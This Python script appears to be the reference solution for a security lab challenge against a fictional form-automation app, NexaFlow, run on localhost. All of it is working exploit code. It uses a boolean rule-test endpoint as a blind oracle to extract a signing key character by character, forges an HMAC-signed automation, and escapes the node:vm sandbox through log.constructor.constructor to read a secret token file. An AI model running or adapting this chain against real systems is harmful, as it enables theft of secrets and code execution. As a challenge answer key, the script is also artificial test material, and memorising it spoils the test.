#!/usr/bin/env python3
"""REST-INS-04 Signed automations: a rule oracle to a trusted dry run. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. REST   OPTIONS /api/v2/forms/{id}/rules announces POST /api/v2/forms/{id}/rules:test in its Link header
                                                                                                     (feature)
  2. REST   rules:test runs a field rule in a data-only node:vm context that also holds the form's
            integration settings; the only answer is {"valid": true|false}: a binary search over the
            automation signing key's 20 hex characters                                               (blind)
  3. page   Administration -> Partner automations: import an automation signed with HMAC-SHA256(key, script);
            signed automations are trusted                                                           (feature)
  4. REST   POST /api/v2/automations/{id}/dry-run runs a trusted script with the host's helper functions
            bound into the context: log.constructor.constructor is the host's Function             (scripting)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2, and at step 4 when the signing key is already known).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
FORM = 1
HEX = "0123456789abcdef"
KEY_LENGTH = 20
KEY = "form.integration.signingKey"
READ_TOKEN = ("log.constructor.constructor('return process')().mainModule.require('fs')"
              f".readFileSync('{TOKEN_FILE}', 'utf8')")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def step1_rule_test_route(nf: NexaFlow) -> str:
    rules = nf.api("GET", f"/api/v2/forms/{FORM}/rules").json()
    print(f"[1] GET /api/v2/forms/{FORM}/rules: form {rules['form']['key']!r}, integration "
          f"{rules['form']['integration']}, {len(rules['rules'])} field rules, e.g. {rules['rules'][0]['rule']!r}")
    r = nf.api("OPTIONS", f"/api/v2/forms/{FORM}/rules")
    link = re.search(r"<([^>]+)>", r.headers.get("Link") or "")
    if not link:
        raise Blocked(f"step 1: OPTIONS announced no related action ({r.status})")
    print(f"    OPTIONS -> {r.status} Allow: {r.headers.get('Allow')}  Link: {r.headers['Link']}")
    return link.group(1)


def valid(nf: NexaFlow, route: str, rule: str) -> bool:
    r = nf.api("POST", route, {"rule": rule, "value": "GB29NWBK60161331926819"})
    if r.status != 200:
        raise Blocked(f"step 2: the rule was refused ({r.status}: {r.text[:200]})")
    return bool(r.json()["valid"])


def step2_signing_key(nf: NexaFlow, route: str) -> str:
    for rule in ("value.startsWith('GB')", "value.startsWith('FR')"):
        print(f"[2] {rule}: {valid(nf, route, rule)}")
    if not valid(nf, route, f"typeof {KEY} === 'string' && {KEY}.length === {KEY_LENGTH}"):
        raise Blocked("step 2: the rule cannot see the integration's signing key")
    print(f"    {KEY} is a string of {KEY_LENGTH} characters")
    key, checks = "", 0
    for _ in range(KEY_LENGTH):              # the largest c with key >= prefix + c is the next character
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if valid(nf, route, f"{KEY} >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not valid(nf, route, f"{KEY} === '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"    automation signing key {key} ({checks} checks, confirmed with ===)")
    return key


def step3_import_signed(nf: NexaFlow, key: str) -> str:
    signature = hmac.new(key.encode(), READ_TOKEN.encode(), hashlib.sha256).hexdigest()
    status, page = nf.post_form("/automation/partner-automations", {
        "name": "Payment audit", "event": "invoice.paid", "script": READ_TOKEN, "signature": signature})
    match = re.search(r"imported as (sig_[0-9a-f]{8})", html.unescape(page))
    if not match:
        error = re.search(r'<div class="flash flash-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 3: the import was refused ({status}: {html.unescape(error.group(1)) if error else ''})")
    print(f"[3] Partner automations: imported 'Payment audit' as {match.group(1)} (signature {signature[:16]}…)")
    return match.group(1)


def step4_node_token(nf: NexaFlow, automation_id: str) -> str:
    r = nf.api("POST", f"/api/v2/automations/{automation_id}/dry-run", {})
    result = str((r.json() or {}).get("result", "")) if r.status == 200 else ""
    if not re.fullmatch(r"\s*[0-9a-f]{32}\s*", result):
        raise Blocked(f"step 4: the dry run did not read the file ({r.status}: {r.text[:200]})")
    print(f"[4] POST /api/v2/automations/{automation_id}/dry-run: signed={r.json()['signed']}, "
          f"result {result.strip()}")
    return result.strip()


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user} (operations); API key {nf.key[:8]}…")
    route = step1_rule_test_route(nf)
    key = step2_signing_key(nf, route)
    automation_id = step3_import_signed(nf, key)
    return step4_node_token(nf, automation_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-automation: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
